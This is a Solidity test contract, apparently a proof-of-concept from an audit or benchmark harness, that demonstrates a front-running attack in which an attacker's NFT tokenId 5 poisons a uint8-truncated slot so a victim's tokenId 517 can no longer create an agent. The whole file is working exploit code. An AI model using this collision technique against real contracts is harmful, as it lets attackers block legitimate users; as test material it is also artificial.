// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L07_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);

        // Attacker owns low tokenId 5; victim owns 261 and 517 (both == 5 mod 256)
        nft.mint(attacker, 5);
        nft.mint(victim, 261);
        nft.mint(victim, 517);

        // probe1: victim legitimately creates agent with tokenId 261
        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("p1"), "proposal", address(0), "url", 261
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreate", address(blueprint), data1);
        assertTrue(okBefore, "probe1 failed");

        // attacker poisons slot 5 (owns token 5)
        vm.prank(attacker);
        blueprint.createAgentWithNFT(keccak256("p2"), "proposal", address(0), "url", 5);

        // probe2: victim creates agent with tokenId 517 (fresh, collides mod 256 with 5)
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("p3"), "proposal", address(0), "url", 517
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreate", address(blueprint), data2);
        assertFalse(okAfter, "victim not blocked - no uint8 downcast collision");
    }
}
